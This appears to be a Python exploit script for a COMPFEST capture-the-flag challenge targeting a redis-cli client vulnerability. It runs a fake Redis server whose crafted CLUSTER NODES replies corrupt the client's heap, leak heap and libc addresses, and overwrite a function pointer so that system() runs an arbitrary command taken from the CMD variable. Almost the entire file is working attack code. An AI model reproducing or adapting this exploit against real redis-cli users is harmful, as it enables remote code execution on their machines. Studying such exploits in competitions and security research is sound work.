#!/usr/bin/env python3
"""Local exploit for the COMPFEST redis-cli 0-day challenge."""

import os
import pty
import re
import socket
import struct
import subprocess
import sys
import threading
import time

HOST, PORT = "127.0.0.1", 6380
BIN = os.environ.get(
    "BIN", os.path.join(os.path.dirname(os.path.abspath(__file__)), "redis-cli")
)
# Offsets for the libc installed in this local environment (glibc 2.42).
MAIN_ARENA_REMAINDER = int(os.environ.get("MAIN_ARENA_REMAINDER", "0x1e7b20"), 0)
SYSTEM = int(os.environ.get("SYSTEM", "0x54490"), 0)


def p64(x):
    return struct.pack("<Q", x)


def bulk(data):
    return b"$" + str(len(data)).encode() + b"\r\n" + data + b"\r\n"


def recv_command(sock, buf):
    while b"\r\n" not in buf:
        d = sock.recv(65536)
        if not d:
            return None, buf
        buf += d
    p = buf.index(b"\r\n")
    argc = int(buf[1:p])
    buf = buf[p + 2:]
    argv = []
    for _ in range(argc):
        while b"\r\n" not in buf:
            buf += sock.recv(65536)
        p = buf.index(b"\r\n")
        n = int(buf[1:p])
        buf = buf[p + 2:]
        while len(buf) < n + 2:
            buf += sock.recv(65536)
        argv.append(buf[:n])
        buf = buf[n + 2:]
    return argv, buf


class ExploitServer:
    def __init__(self):
        self.lock = threading.Lock()
        self.nodes_count = 0
        self.heap_base = None
        self.libc_leak = None
        self.libc_base = None
        self.heap_ready = threading.Event()
        self.libc_ready = threading.Event()
        self.stop = threading.Event()

        # Keep every friend line exactly the same length as the layout used to
        # derive the offsets.  F0 and F2 deliberately refuse connections.
        self.roles = [
            ("L", 9001), ("E0", PORT), ("X", 9002), ("E1", PORT),
            ("Z0", 9004), ("Z1", 9005), ("Z2", 9006),
            ("Z3", 9007), ("Z4", 9008),
        ]
        ids = {r: chr(98 + i) * 40 for i, (r, _) in enumerate(self.roles)}
        out = bytearray()
        for role, port in self.roles:
            out += (f"{ids[role]} 127.0.0.1:{port}@{port + 10000} "
                    "master - 0 0 1 connected 0\n").encode()

        # Four positive OOB writes, all with the byte value 1:
        #   21132: F0->ip low byte, yielding the initial heap disclosure
        #   21172: F0 flags FRIEND -> MYSELF, so the bad ip is not freed
        #   37717: F0 flags-list chunk size 0x41 -> 0x141
        #   71253: F2 flags-list chunk size 0x41 -> 0x141
        slots = "21132 21172 37717 71253"
        # Shorten only the final/root ID by 12 bytes.  The complete response
        # remains 907 bytes, preserving all heap offsets from the baseline.
        out += (f"{'a' * 28} 127.0.0.1:{PORT}@{PORT + 10000} "
                f"myself,master - 0 0 1 connected {slots}\n").encode()
        self.root_reply = bytes(out)
        assert len(self.root_reply) == 907

    def leak_payload(self):
        if not self.heap_ready.wait(3):
            raise RuntimeError("timed out waiting for the heap leak")
        root = self.heap_base

        # This allocation is served from F0's forged 0x140 tcache chunk at
        # root+0x93b0.  F1/E0 starts 0x60 bytes later.
        data = bytearray(0x130)
        data[:2] = b"x\n"             # invalid CLUSTER NODES line
        e0 = 0x60
        # The overlapping copy also covers E0's real malloc header.
        data[e0 - 8:e0] = p64(0x40a1)
        data[e0 + 0x00:e0 + 0x08] = p64(0)              # context
        data[e0 + 0x08:e0 + 0x10] = p64(0)              # name
        # Connecting E0 consumes 0x2d0 bytes from F0's unsorted chunk.  The
        # remainder at root+0x55a0 still contains main_arena fd/bk pointers.
        data[e0 + 0x10:e0 + 0x18] = p64(root + 0x55a0)
        data[e0 + 0x18:e0 + 0x1c] = struct.pack("<I", 9002)
        data[e0 + 0x38:e0 + 0x3c] = struct.pack("<I", 1)
        return bytes(data)

    def shell_payload(self):
        if not self.heap_ready.wait(3):
            raise RuntimeError("timed out waiting for the heap leak")
        if self.libc_base is None and not self.libc_ready.wait(3):
            raise RuntimeError("timed out waiting for the libc leak")

        root = self.heap_base
        base = root + 0x116b0          # forged F2 flags-list allocation
        fake = base + 0x20
        command = os.environ.get("CMD", "touch /tmp/PWNED").encode() + b"\x00"
        if len(command) > 0x68:
            raise ValueError("CMD is too long")

        data = bytearray(0x130)
        data[:2] = b"x\n"
        # The first 16 user bytes become tcache metadata when reply->str is
        # released, so keep the command after them.
        data[0x30:0x30 + len(command)] = command

        # A zeroed fake redisContext starts at +0x20.  F3/E1 begins at
        # payload+0xa0, so its context pointer lies harmlessly inside errstr.
        data[0xa0:0xa8] = p64(fake)
        data[0x20 + 0xf0:0x20 + 0xf8] = p64(base + 0x30)
        data[0x20 + 0xf8:0x20 + 0x100] = p64(self.libc_base + SYSTEM)
        return bytes(data)

    def handle(self, conn):
        buf = b""
        try:
            while not self.stop.is_set():
                argv, buf = recv_command(conn, buf)
                if argv is None:
                    return
                upper = [x.upper() for x in argv]
                if upper[0] == b"INFO":
                    conn.sendall(bulk(b"redis_version:8.10.0\r\ncluster_enabled:1\r\n"))
                elif upper[:2] == [b"CLUSTER", b"NODES"]:
                    with self.lock:
                        self.nodes_count += 1
                        n = self.nodes_count
                    if n == 1:
                        response = self.root_reply
                    elif n == 2:
                        response = self.leak_payload()
                    elif n == 3:
                        response = self.shell_payload()
                    else:
                        response = (b"f" * 40 +
                                    b" 127.0.0.1:6380@16380 myself,master - 0 0 1 connected\n")
                    conn.sendall(bulk(response))
                elif upper[0] == b"DBSIZE":
                    conn.sendall(b":0\r\n")
                elif upper[:2] == [b"CLUSTER", b"INFO"]:
                    conn.sendall(bulk(b"cluster_state:ok\r\n"))
                else:
                    conn.sendall(b"+OK\r\n")
        except (BrokenPipeError, ConnectionResetError, OSError):
            pass
        finally:
            conn.close()

    def serve(self, listener):
        listener.settimeout(0.2)
        while not self.stop.is_set():
            try:
                conn, _ = listener.accept()
            except socket.timeout:
                continue
            threading.Thread(target=self.handle, args=(conn,), daemon=True).start()

    def consume_output(self, output):
        all_output = bytearray()
        heap_prefix = b"Could not connect to Redis at "
        libc_prefix = b"[ERR] Unable to load info for node "
        while True:
            try:
                b = output.read(1)
            except OSError as exc:
                # Linux PTY masters report EIO after the slave closes.
                if exc.errno == 5:
                    break
                raise
            if not b:
                break
            sys.stdout.buffer.write(b)
            sys.stdout.buffer.flush()
            all_output += b

            if self.heap_base is None:
                p = all_output.find(heap_prefix)
                if p >= 0:
                    p += len(heap_prefix)
                    q = all_output.find(b":9001:", p)
                    if q >= 0 and q - p == 5:
                        disclosed = int.from_bytes(b"\x30" + all_output[p:q], "little")
                        self.heap_base = disclosed - 0x42c0
                        print(f"\n[+] heap root node = {self.heap_base:#x}", flush=True)
                        self.heap_ready.set()

            if self.libc_leak is None:
                p = all_output.find(libc_prefix)
                if p >= 0:
                    p += len(libc_prefix)
                    q = all_output.find(b":9002", p)
                    if q >= 0 and 5 <= q - p <= 6:
                        self.libc_leak = int.from_bytes(all_output[p:q].ljust(8, b"\0"), "little")
                        print(f"\n[+] unsorted-bin leak = {self.libc_leak:#x}", flush=True)
                        self.libc_base = self.libc_leak - MAIN_ARENA_REMAINDER
                        print(f"[+] derived libc base = {self.libc_base:#x}", flush=True)
                        self.libc_ready.set()


def main():
    try:
        os.unlink("/tmp/PWNED")
    except FileNotFoundError:
        pass

    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind((HOST, PORT))
    listener.listen()

    srv = ExploitServer()
    threading.Thread(target=srv.serve, args=(listener,), daemon=True).start()
    # A PTY keeps redis-cli's stdout line-buffered.  That lets us consume the
    # binary libc disclosure before the later friend requests its response.
    master, slave = pty.openpty()
    child_env = dict(os.environ)
    child_env["TERM"] = "dumb"        # retain line buffering without colors
    proc = subprocess.Popen([BIN, "--cluster", "check", f"{HOST}:{PORT}"],
                            stdout=slave, stderr=slave, close_fds=True,
                            env=child_env)
    os.close(slave)
    with os.fdopen(master, "rb", buffering=0) as output:
        srv.consume_output(output)
    proc.wait()
    srv.stop.set()
    listener.close()

    if os.path.exists("/tmp/PWNED"):
        print(f"\n[+] SUCCESS: system() ran; /tmp/PWNED exists (exit={proc.returncode})")
        return 0
    print(f"\n[-] exploit failed (exit={proc.returncode})")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
